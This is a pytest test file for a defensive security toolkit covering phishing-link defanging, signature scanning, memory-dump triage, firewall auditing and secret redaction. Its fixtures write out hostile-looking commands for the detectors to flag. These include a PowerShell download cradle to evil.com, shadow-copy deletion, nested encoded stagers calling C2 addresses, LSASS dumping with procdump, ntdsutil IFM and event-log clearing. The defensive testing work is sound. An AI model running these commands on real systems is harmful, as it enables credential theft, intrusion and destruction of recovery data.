"""Unit tests for all 10 blue team defense tools."""

import os
import tempfile
import pytest

from blue_team_defense.tools.phishing_link_defanger import execute_phishing_link_defanger
from blue_team_defense.tools.file_entropy_triage import execute_file_entropy_triage
from blue_team_defense.tools.password_entropy_auditor import execute_password_entropy_auditor
from blue_team_defense.tools.defender_posture_checker import execute_defender_posture_checker
from blue_team_defense.tools.yara_rule_scanner import execute_yara_rule_scanner
from blue_team_defense.tools.decoy_canary_generator import execute_decoy_canary_generator
from blue_team_defense.tools.hash_integrity_baseline import execute_hash_integrity_baseline
from blue_team_defense.tools.memory_dump_string_extractor import execute_memory_dump_string_extractor
from blue_team_defense.tools.usb_storage_forensics import execute_usb_storage_forensics
from blue_team_defense.tools.firewall_rule_auditor import execute_firewall_rule_auditor


def test_phishing_link_defanger():
    sample_url = "https://secure-login.test.com/auth?utm_source=spam&token=abc"
    res = execute_phishing_link_defanger(input_url=sample_url, defang=True, strip_tracking=True)
    assert res["status"] == "success"
    assert "hxxps://" in res["records"][0]["defanged"]
    assert "utm_source" not in res["records"][0]["sanitized"]

    phish_path = execute_phishing_link_defanger(input_url="https://login-verify.evil.example/login")
    assert phish_path["records"][0]["is_suspicious"] is True


def test_file_entropy_triage():
    with tempfile.NamedTemporaryFile(delete=False) as tf:
        tf.write(b"Normal English text repeated multiple times. " * 50)
        tf_name = tf.name

    try:
        res = execute_file_entropy_triage(file_path=tf_name)
        assert res["status"] == "success"
        assert res["overall_entropy"] > 0.0
        assert "classification" in res
    finally:
        if os.path.exists(tf_name):
            os.remove(tf_name)


def test_password_entropy_auditor():
    res = execute_password_entropy_auditor(password="CorrectHorseBatteryStaple123!")
    assert res["status"] == "success"
    assert res["entropy_bits"] >= 50.0
    assert "rating" in res

    with pytest.raises(ValueError):
        execute_password_entropy_auditor(generate_length=3)


def test_defender_posture_checker():
    res = execute_defender_posture_checker()
    assert res["status"] == "success"
    assert "overall_posture_score" in res


def test_yara_rule_scanner():
    with tempfile.TemporaryDirectory() as tmpdir:
        dummy_file = os.path.join(tmpdir, "script.ps1")
        with open(dummy_file, "w") as f:
            f.write("IEX (New-Object Net.WebClient).DownloadString('http://evil.com')")
        res = execute_yara_rule_scanner(target_dir=tmpdir)
        assert res["status"] == "success"
        assert res["flagged_files_count"] >= 1


def test_decoy_canary_generator():
    with tempfile.TemporaryDirectory() as tmpdir:
        out_canary = os.path.join(tmpdir, "canary.pdf")
        res = execute_decoy_canary_generator(file_type="pdf", output_path=out_canary)
        assert res["status"] == "success"
        assert os.path.isfile(out_canary)
        assert "canary_token" in res


def test_hash_integrity_baseline():
    with tempfile.TemporaryDirectory() as tmpdir:
        f1 = os.path.join(tmpdir, "f1.txt")
        with open(f1, "w") as f:
            f.write("data 1")
        base_file = os.path.join(tmpdir, "baseline.json")
        res_create = execute_hash_integrity_baseline(directory=tmpdir, baseline_file=base_file, mode="create")
        assert res_create["status"] == "success"
        assert os.path.isfile(base_file)

        res_verify = execute_hash_integrity_baseline(directory=tmpdir, baseline_file=base_file, mode="verify")
        assert res_verify["status"] == "success"
        assert res_verify["tampering_detected"] is False


def test_memory_dump_string_extractor():
    with tempfile.NamedTemporaryFile(delete=False) as tf:
        tf.write(b"\x00\x00\x00http://evil-c2.com/beacon\x00\x00\x00malware.exe\x00")
        tf_name = tf.name

    try:
        res = execute_memory_dump_string_extractor(file_path=tf_name)
        assert res["status"] == "success"
        assert len(res["indicators"]["urls_found"]) >= 1
    finally:
        if os.path.exists(tf_name):
            os.remove(tf_name)


def test_usb_storage_forensics():
    res = execute_usb_storage_forensics()
    assert res["status"] == "success"
    assert "devices_found_count" in res


def test_firewall_rule_auditor():
    res = execute_firewall_rule_auditor()
    assert res["status"] == "success"
    assert "total_rules_audited" in res


def test_phishing_defanger_modern_vectors_and_redaction():
    # Path @ must NOT trigger userinfo false positive; netloc user:pass@ MUST trigger and redact
    clean_social = execute_phishing_link_defanger(input_url="https://example.com/@abdelrahman/post")
    assert clean_social["records"][0]["is_suspicious"] is False

    # Modern vectors: shortener, open redirect, high-risk TLD, non-ASCII homograph, creds + public IP
    mixed_text = (
        "Click https://user:secret123@203.0.113.45:8443/login?redirect=https://evil.zip/p&utm_source=mail "
        "or https://bit.ly/3xTest or https://exаmple.top/verify "
        "and http://192.168.1.50/router or ms-msdt:/id"
    )
    res = execute_phishing_link_defanger(text_content=mixed_text)
    assert res["status"] == "success"
    assert res["processed_count"] == 5

    ip_rec, short_rec, unicode_rec, priv_rec, msdt_rec = res["records"]
    assert "[REDACTED-SECRET]" in ip_rec["defanged"]
    assert "secret123" not in ip_rec["defanged"]
    assert "secret123" not in ip_rec["original"]
    assert "[REDACTED-IP]" in ip_rec["defanged"]
    assert "203.0.113.45" not in ip_rec["sanitized"]
    assert any("open-redirect" in i.lower() for i in ip_rec["phishing_indicators"])

    assert any("shortener" in i.lower() for i in short_rec["phishing_indicators"])
    assert any("non-ascii" in i.lower() for i in unicode_rec["phishing_indicators"])
    assert any("high-risk" in i.lower() for i in unicode_rec["phishing_indicators"])
    assert "192[.]168[.]1[.]50" in priv_rec["defanged"]
    assert "[BLOCKED-SCHEME:ms-msdt]" in msdt_rec["defanged"]
    assert msdt_rec["is_suspicious"] is True


def test_firewall_auditor_severity_risky_ports_and_ip_redaction():
    sample_rules = [
        {
            "Rule Name": "Wide Open Test",
            "Direction": "In",
            "Action": "Allow",
            "Enabled": "Yes",
            "LocalPort": "Any",
            "RemoteIP": "Any",
        },
        {
            "Rule Name": "SMB NetBIOS Range",
            "Direction": "In",
            "Action": "Allow",
            "Enabled": "Yes",
            "LocalPort": "135-139, 445",
            "RemoteIP": "203.0.113.77",
        },
        {
            "Rule Name": "Internal Admin Subnet",
            "Direction": "In",
            "Action": "Allow",
            "Enabled": "Yes",
            "LocalPort": "3389",
            "RemoteIP": "10.20.0.0/16",
        },
    ]
    res = execute_firewall_rule_auditor(rules_override=sample_rules)
    assert res["rule_source"] == "custom_input"
    assert res["highest_severity"] == "CRITICAL"
    assert res["permissive_rules_flagged_count"] == 3
    assert res["summary_by_severity"] == {"CRITICAL": 1, "HIGH": 2, "MEDIUM": 0}

    smb_rule = res["permissive_rules"][1]
    assert smb_rule["remote_ip"] == "[REDACTED-IP]"
    assert any("445/SMB" in f for f in smb_rule["flags"])
    assert res["permissive_rules"][2]["remote_ip"] == "10.20.0.0/16"


def test_blue_team_privacy_ipv6_tokens_defender_honest_failure_and_phishing(monkeypatch):
    from types import SimpleNamespace
    from blue_team_defense.tools import defender_posture_checker as dpc
    from blue_team_defense.tools._privacy import is_public_ip, sanitize_ioc_text

    assert is_public_ip("2001:db8::1") is True
    assert is_public_ip("::ffff:203.0.113.9") is True
    assert is_public_ip("::1") is False
    assert is_public_ip("::ffff:127.0.0.1") is False

    raw = (
        r"time=10:12:45 peer=[2001:db8::1]:443 mapped=::ffff:203.0.113.9 lo=::1 "
        r"Bearer github_pat_1234567890abcdef1234 xoxb-1234567890-abcdef "
        r"C:\Users\abdelrahman\ioc.txt C:\Users\Public\ok.txt"
    )
    cleaned = sanitize_ioc_text(raw)
    assert "10:12:45" in cleaned
    assert "::1" in cleaned
    assert "2001:db8::1" not in cleaned
    assert "203.0.113.9" not in cleaned
    assert "github_pat_1234567890abcdef1234" not in cleaned
    assert "xoxb-1234567890-abcdef" not in cleaned
    assert r"C:\Users\[REDACTED-USER]\ioc.txt" in cleaned
    assert r"C:\Users\Public\ok.txt" in cleaned
    assert sanitize_ioc_text(cleaned) == cleaned

    app_phish = execute_phishing_link_defanger(input_url="ms-appinstaller:?source=https://evil.com")
    assert app_phish["records"][0]["is_suspicious"] is True

    # Honest failure guard: PowerShell/netsh unavailable or one profile OFF must NEVER fake SECURE 100/100
    monkeypatch.setattr(dpc.subprocess, "run", lambda *a, **kw: (_ for _ in ()).throw(OSError("blocked")))
    monkeypatch.setattr(dpc.platform, "system", lambda: "Windows")
    unavail = execute_defender_posture_checker()
    assert unavail["overall_posture_score"] == 0
    assert unavail["posture_grade"] == "UNAVAILABLE"
    assert unavail["defender"]["status"] == "unavailable"

    def fake_mixed_firewall(*args, **kwargs):
        cmd = args[0]
        if cmd[0] == "netsh":
            return SimpleNamespace(returncode=0, stdout="Domain State ON\nPublic State OFF\n")
        return SimpleNamespace(returncode=1, stdout="")

    monkeypatch.setattr(dpc.subprocess, "run", fake_mixed_firewall)
    degraded = execute_defender_posture_checker()
    assert degraded["firewall"]["firewall_active"] is False
    assert degraded["firewall"]["status"] == "degraded"
    assert degraded["posture_grade"] == "AT_RISK"


def test_memory_yara_firewall_ipv6_wildcard_and_forward_slash_privacy(tmp_path):
    import base64
    from blue_team_defense.tools._privacy import sanitize_ioc_text
    from blue_team_defense.tools.memory_dump_string_extractor import execute_memory_dump_string_extractor
    from blue_team_defense.tools.yara_rule_scanner import execute_yara_rule_scanner

    fwd = "Token myTok99 x-api-key=secret-42 C:/Users/abdelrahman/mem.dmp C:/Users/Public/ok.txt"
    scrubbed = sanitize_ioc_text(fwd)
    assert sanitize_ioc_text(scrubbed) == scrubbed
    assert "myTok99" not in scrubbed
    assert "secret-42" not in scrubbed
    assert "abdelrahman" not in scrubbed
    assert "C:/Users/[REDACTED-USER]/mem.dmp" in scrubbed
    assert "C:/Users/Public/ok.txt" in scrubbed

    ps_script = "vssadmin delete shadows /all; Invoke-RestMethod http://198.51.100.88/c2"
    b64 = base64.b64encode(ps_script.encode("utf-16-le")).decode("ascii")
    dump_file = tmp_path / "proc.dmp"
    dump_file.write_bytes(
        b"MZ"
        + f"powershell -Enc {b64}\x00http://198.51.100.88/beacon\x00198.51.100.88\x00".encode("ascii")
        + b"\x00vssadmin.exe delete shadows /all\x00sk-proj-TestSecretKey1234567890abcd\x00"
    )
    mem_res = execute_memory_dump_string_extractor(str(dump_file))
    assert mem_res["status"] == "success"
    assert "[REDACTED-IP]" in mem_res["indicators"]["ips_found"]
    assert all("198.51.100.88" not in ip for ip in mem_res["indicators"]["ips_found"])
    assert all("198.51.100.88" not in u for u in mem_res["indicators"]["urls_found"])
    decoded = mem_res["indicators"]["decoded_ps_commands"]
    assert decoded and "vssadmin delete shadows" in decoded[0]
    assert "[REDACTED-IP]" in decoded[0] and "198.51.100.88" not in decoded[0]

    yara_res = execute_yara_rule_scanner(str(tmp_path))
    assert yara_res["flagged_files_count"] == 1
    match_ids = {m["signature_id"]: m for m in yara_res["flagged_files"][0]["matches"]}
    assert "SUSP_DEFENDER_SHADOW_TAMPER" in match_ids
    assert "SUSP_EXPOSED_API_SECRET" in match_ids
    assert match_ids["SUSP_EXPOSED_API_SECRET"]["snippet"] == "[REDACTED-SECRET]"

    fw_v6 = execute_firewall_rule_auditor(
        rules_override=[
            {
                "Rule Name": "Open IPv6 Exposed C:/Users/abdelrahman/srv.exe",
                "Direction": "In",
                "Action": "Allow",
                "Enabled": "Yes",
                "LocalPort": "Any",
                "RemoteIP": "::/0",
            }
        ]
    )
    assert fw_v6["highest_severity"] == "CRITICAL"
    assert "abdelrahman" not in fw_v6["permissive_rules"][0]["rule_name"]


def test_privacy_proxy_auth_quoted_kv_and_prose_preservation():
    from blue_team_defense.tools._privacy import sanitize_ioc_text

    sample = (
        "Proxy-Authorization: Basic dXNlcjpwYXNz "
        "X-Api-Key: header_secret_88 "
        "password=\"qSecret#9\" client_secret='cSecret' "
        "Basic docs and Token_name stay untouched"
    )
    once = sanitize_ioc_text(sample)
    assert sanitize_ioc_text(once) == once
    assert "dXNlcjpwYXNz" not in once
    assert "header_secret_88" not in once
    assert "qSecret#9" not in once
    assert "cSecret" not in once
    assert "Basic docs" in once
    assert "Token_name" in once


def test_usb_honest_forensics_firewall_multitoken_and_yara_lsass_rules(tmp_path):
    from blue_team_defense.tools.yara_rule_scanner import execute_yara_rule_scanner

    usb_skipped = execute_usb_storage_forensics(scan_registry=False)
    assert usb_skipped["data_source"] == "skipped"
    assert usb_skipped["devices_found_count"] == 0
    assert usb_skipped["usb_devices"] == []

    usb_demo = execute_usb_storage_forensics(scan_registry=False, include_sample_fallback=True)
    assert usb_demo["data_source"] == "sample_fallback"
    assert usb_demo["devices_found_count"] == 2

    fw_multi = execute_firewall_rule_auditor(
        rules_override=[
            {
                "Rule Name": "Comma Listed Ingress",
                "Direction": "In",
                "Action": "Allow",
                "Enabled": "Yes",
                "LocalPort": "80, Any",
                "RemoteIP": "10.0.0.5, 0.0.0.0/0",
            }
        ]
    )
    assert fw_multi["highest_severity"] == "CRITICAL"
    assert fw_multi["permissive_rules_flagged_count"] == 1

    pe_only = tmp_path / "benign.exe"
    pe_only.write_bytes(b"MZ" + b"\x00" * 64)
    lsass_bat = tmp_path / "dump.bat"
    lsass_bat.write_text("procdump.exe -ma lsass.exe lsass.dmp\r\n", encoding="utf-8")

    no_info = execute_yara_rule_scanner(
        str(tmp_path),
        signatures=None,
        include_info=False,
    )
    assert no_info["highest_severity"] == "CRITICAL"
    assert no_info["flagged_files_count"] == 1
    assert no_info["flagged_files"][0]["matches"][0]["signature_id"] == "SUSP_LSASS_CREDENTIAL_DUMP"

    bad_custom = [{"id": "BAD_REGEX", "name": "Broken", "type": "regex", "pattern": "[unclosed", "severity": "LOW"}]
    safe_res = execute_yara_rule_scanner(str(tmp_path), signatures=bad_custom)
    assert safe_res["status"] == "success"
    assert safe_res["flagged_files_count"] == 0


def test_privacy_prose_json_linux_home_ipv6_defang_and_credential_hardening(monkeypatch):
    import json as json_mod
    from types import SimpleNamespace
    from blue_team_defense.tools import defender_posture_checker as dpc
    from blue_team_defense.tools._privacy import sanitize_ioc_text

    sample = (
        "Token bucket ready; Basic docs ok; home=/home/abdelrahman/bin; "
        "--password=\"qSec!\" {\"client_secret\": \"sec_12345\", \"Proxy-Authorization\": \"Basic dXNlcjpwYXNz\"} "
        "x-goog-api-key: raw_goog_1 Authorization: raw_hdr_2 "
        "ci=ghs_serviceToken1234 pat=github_pat_1234567890abcd hf=hf_abcdef123456"
    )
    once = sanitize_ioc_text(sample)
    assert sanitize_ioc_text(once) == once
    assert "Token bucket ready" in once
    assert "Basic docs ok" in once
    assert "/home/[REDACTED-USER]/bin" in once
    assert "abdelrahman" not in once
    assert "--password=\"[REDACTED-SECRET]\"" in once
    assert "\"client_secret\": \"[REDACTED-SECRET]\"" in once
    assert "\"Proxy-Authorization\": \"Basic [REDACTED-SECRET]\"" in once
    for leaked in ("qSec!", "sec_12345", "dXNlcjpwYXNz", "raw_goog_1", "raw_hdr_2", "ghs_serviceToken1234", "github_pat_1234567890abcd", "hf_abcdef123456"):
        assert leaked not in once

    # IPv6 phishing URL redaction across authority, fragment, and text extraction
    v6_res = execute_phishing_link_defanger(
        text_content="Inspect https://[2001:db8::1]:8443/login?utm_source=x#203.0.113.9 and http://[::1]:8080/ok"
    )
    assert len(v6_res["records"]) == 2
    pub_rec, lo_rec = v6_res["records"]
    assert "2001:db8::1" not in pub_rec["defanged"]
    assert "203.0.113.9" not in pub_rec["defanged"]
    assert pub_rec["defanged"].count("[REDACTED-IP]") == 2
    assert "utm_source" not in pub_rec["sanitized"]
    assert any("numerical IP address" in ind for ind in pub_rec["phishing_indicators"])
    assert "[::1]:8080" in lo_rec["defanged"]

    # Windows LSASS RunAsPPL & WDigest credential-guard hardening posture signals
    adv = dpc.evaluate_credential_guard_signals(0, 1)
    assert adv["status"] == "advisory"
    assert adv["lsa_ppl_enabled"] is False
    assert adv["wdigest_cleartext_disabled"] is False
    assert len(adv["advisories"]) == 2

    hard = dpc.evaluate_credential_guard_signals(1, 0)
    assert hard["status"] == "hardened"
    assert hard["advisories"] == []

    def fake_hardened(*args, **kwargs):
        cmd_str = " ".join(args[0])
        if "Get-MpComputerStatus" in cmd_str:
            return SimpleNamespace(
                returncode=0,
                stdout=json_mod.dumps(
                    {
                        "RealTimeProtectionEnabled": True,
                        "AntivirusEnabled": True,
                        "BehaviorMonitorEnabled": True,
                        "IoavProtectionEnabled": True,
                        "IsTamperProtected": True,
                    }
                ),
            )
        if "RunAsPPL" in cmd_str:
            return SimpleNamespace(returncode=0, stdout=json_mod.dumps({"RunAsPPL": 1, "UseLogonCredential": 0}))
        return SimpleNamespace(returncode=0, stdout="Domain State ON\nPublic State ON\n")

    monkeypatch.setattr(dpc.platform, "system", lambda: "Windows")
    monkeypatch.setattr(dpc.subprocess, "run", fake_hardened)
    full_res = dpc.execute_defender_posture_checker()
    assert full_res["overall_posture_score"] == 100
    assert full_res["posture_grade"] == "SECURE"
    assert full_res["defender"]["tamper_protection"] is True
    assert full_res["credential_hardening"]["status"] == "hardened"


def test_nested_ps_decode_embedded_iocs_invalid_regex_privacy_and_yara_wmi_audit_rules(tmp_path):
    import base64
    from blue_team_defense.tools._privacy import sanitize_ioc_text
    from blue_team_defense.tools.yara_rule_scanner import execute_yara_rule_scanner

    # Nested PowerShell -EncodedCommand (stage 1 -> stage 2) with public IP & LOLBin indicator
    inner_cmd = "wevtutil.exe cl Security; Invoke-RestMethod http://198.51.100.77:8443/stage2"
    inner_b64 = base64.b64encode(inner_cmd.encode("utf-16-le")).decode("ascii")
    outer_cmd = f"powershell -nop -enc {inner_b64}"
    outer_b64 = base64.b64encode(outer_cmd.encode("utf-16-le")).decode("ascii")

    dump = tmp_path / "nested_mem.bin"
    dump.write_bytes(
        b"\x00\x00"
        + f"cmd /c powershell -e {outer_b64}\x00".encode("ascii")
        + b"C2=https://203.0.113.44/dropper.ps1\x000.0.0.0\x00"
    )

    mem_res = execute_memory_dump_string_extractor(str(dump))
    assert mem_res["status"] == "success"
    decoded_list = mem_res["indicators"]["decoded_ps_commands"]
    assert decoded_list and "wevtutil.exe cl Security" in decoded_list[0]
    assert " | " in decoded_list[0]
    assert "198.51.100.77" not in decoded_list[0]
    assert "[REDACTED-IP]" in decoded_list[0]
    assert any("hxxps://" not in u and "[REDACTED-IP]" in u for u in mem_res["indicators"]["urls_found"])
    assert "[REDACTED-IP]" in mem_res["indicators"]["ips_found"]
    assert "0.0.0.0" in mem_res["indicators"]["ips_found"]
    assert any("wevtutil" in item.lower() for item in mem_res["indicators"]["suspicious_indicators"])

    # Invalid filter_regex returns clean error instead of raising re.error
    bad_rx = execute_memory_dump_string_extractor(str(dump), filter_regex="[unclosed")
    assert bad_rx["status"] == "error"

    # Missing path sanitizes user directory in error message
    missing = execute_memory_dump_string_extractor("C:\\Users\\abdelrahman\\secret\\missing.dmp")
    assert missing["status"] == "error"
    assert "abdelrahman" not in missing["message"]
    assert "[REDACTED-USER]" in missing["message"]

    # New CLI --flag whitespace & secret_key privacy rules
    priv_txt = sanitize_ioc_text("--secret-key sKey_9911 --refresh-token rTok_7788 sk-proj-short12345678 gsk_abcd1234567890")
    assert priv_txt == sanitize_ioc_text(priv_txt)
    for leaked in ("sKey_9911", "rTok_7788", "sk-proj-short12345678", "gsk_abcd1234567890"):
        assert leaked not in priv_txt

    # New YARA rules for WMI persistence, ntdsutil IFM, and short/new provider API keys
    script_dir = tmp_path / "yara_samples"
    script_dir.mkdir()
    (script_dir / "triage.ps1").write_text(
        "ntdsutil 'ac i ntds' ifm; CommandLineEventConsumer; wevtutil cl System; gsk_abcd1234567890",
        encoding="utf-8",
    )
    yara_res = execute_yara_rule_scanner(str(script_dir), include_info=False)
    ids = {m["signature_id"]: m for m in yara_res["flagged_files"][0]["matches"]}
    assert "SUSP_LSASS_CREDENTIAL_DUMP" in ids
    assert "SUSP_WMI_AUDIT_TAMPER" in ids
    assert "SUSP_EXPOSED_API_SECRET" in ids
    assert ids["SUSP_EXPOSED_API_SECRET"]["snippet"] == "[REDACTED-SECRET]"


def test_cycle_235_privacy_boundaries_yara_defanger_entropy_and_baseline_hardening(tmp_path):
    from blue_team_defense.tools._privacy import sanitize_ioc_text
    from blue_team_defense.tools.file_entropy_triage import execute_file_entropy_triage
    from blue_team_defense.tools.hash_integrity_baseline import execute_hash_integrity_baseline
    from blue_team_defense.tools.phishing_link_defanger import execute_phishing_link_defanger
    from blue_team_defense.tools.yara_rule_scanner import execute_yara_rule_scanner

    # 1. Privacy regex hardening: bracket/semicolon stops, private_key, 12-char AQ/SG, <USER> preservation
    raw = (
        r"[--private-key priv_9911] auth=AQ.Abcdef123456 sg=SG.Abcdef123456 "
        r"PATH=C:\Users\abdelrahman\bin;C:\Users\<USER>\ok;/home/abdelrahman/tools;/home/<USER>/ok"
    )
    cleaned = sanitize_ioc_text(raw)
    assert sanitize_ioc_text(cleaned) == cleaned
    for leaked in ("priv_9911", "AQ.Abcdef123456", "SG.Abcdef123456", "abdelrahman"):
        assert leaked not in cleaned
    assert r"[--private-key [REDACTED-SECRET]]" in cleaned
    assert r"C:\Users\[REDACTED-USER]\bin;C:\Users\<USER>\ok" in cleaned
    assert "/home/[REDACTED-USER]/tools;/home/<USER>/ok" in cleaned

    # 2. YARA boundary secret scrub BEFORE [:60] slice + new LOLBin/PowerShell rules
    payload_dir = tmp_path / "yara_v2"
    payload_dir.mkdir()
    straddling_secret = ("A" * 46) + " AQ.Abcdef123456"
    custom_rule = [{"id": "STRADDLE_TEST", "name": "Straddle", "type": "regex", "pattern": r"A+\s+AQ\.[^\s]+", "severity": "HIGH"}]
    (payload_dir / "straddle.txt").write_text(straddling_secret, encoding="utf-8")
    straddle_res = execute_yara_rule_scanner(str(payload_dir), signatures=custom_rule)
    snippet = straddle_res["flagged_files"][0]["matches"][0]["snippet"]
    assert "AQ." not in snippet and "Abcdef" not in snippet
    assert "[REDACT" in snippet

    (payload_dir / "stager.ps1").write_text(
        "[Reflection.Assembly]::Load([Convert]::FromBase64String('QQ==')); "
        "schtasks /create /tn Updater /tr calc.exe; aq=AQ.Abcdef123456",
        encoding="utf-8",
    )
    yara_res = execute_yara_rule_scanner(str(payload_dir), include_info=False)
    sig_map = {
        m["signature_id"]
        for entry in yara_res["flagged_files"]
        for m in entry["matches"]
    }
    assert {"SUSP_POWERSHELL_DOWNLOAD", "SUSP_LOLBIN_STAGER", "SUSP_EXPOSED_API_SECRET"} <= sig_map

    # 3. Phishing extractor captures ms-appinstaller & data schemes from raw text
    ext_res = execute_phishing_link_defanger(
        text_content="Open ms-appinstaller:?source=https://evil.zip/app.msix or data:text/html;base64,PHNjcmlwdD4= safely."
    )
    assert ext_res["processed_count"] == 2
    assert all(rec["is_suspicious"] for rec in ext_res["records"])
    assert any("[BLOCKED-SCHEME:ms-appinstaller]" in rec["defanged"] for rec in ext_res["records"])
    assert any("[BLOCKED-SCHEME:data]" in rec["defanged"] for rec in ext_res["records"])

    # 4. File entropy validation & path redaction + hash baseline malformed JSON guard
    bad_chunk = execute_file_entropy_triage("sample.bin", chunk_size=0)
    assert bad_chunk["status"] == "error"
    missing_ent = execute_file_entropy_triage(r"C:\Users\abdelrahman\missing_203.0.113.5.bin")
    assert missing_ent["status"] == "error"
    assert "abdelrahman" not in missing_ent["message"] and "203.0.113.5" not in missing_ent["message"]
    assert "[REDACTED-IP].bin" in missing_ent["message"]
    assert sanitize_ioc_text("oid=1.2.3.4.5 end.") == "oid=1.2.3.4.5 end."

    user_sample = tmp_path / "sample_203.0.113.5.txt"
    user_sample.write_text("clean telemetry sample " * 10, encoding="utf-8")
    ok_ent = execute_file_entropy_triage(str(user_sample))
    assert ok_ent["status"] == "success"
    assert "203.0.113.5" not in ok_ent["file_path"]
    assert "[REDACTED-IP].txt" in ok_ent["file_path"]
    if os.name == "nt" and "\\users\\" in str(user_sample).lower():
        assert "[REDACTED-USER]" in ok_ent["file_path"]

    bad_manifest = tmp_path / "bad_manifest.json"
    bad_manifest.write_text("{broken json", encoding="utf-8")
    bad_verify = execute_hash_integrity_baseline(directory=str(payload_dir), baseline_file=str(bad_manifest), mode="verify")
    assert bad_verify["status"] == "error"
    not_dict_manifest = tmp_path / "list_manifest.json"
    not_dict_manifest.write_text("[]", encoding="utf-8")
    list_verify = execute_hash_integrity_baseline(directory=str(payload_dir), baseline_file=str(not_dict_manifest), mode="verify")
    assert list_verify["status"] == "error"
    created = execute_hash_integrity_baseline(directory=str(payload_dir), baseline_file=str(tmp_path / "b_203.0.113.5.json"), mode="create")
    assert created["status"] == "success"
    assert "[REDACTED-IP].json" in created["baseline_file"]
    assert "203.0.113.5" not in created["baseline_file"]



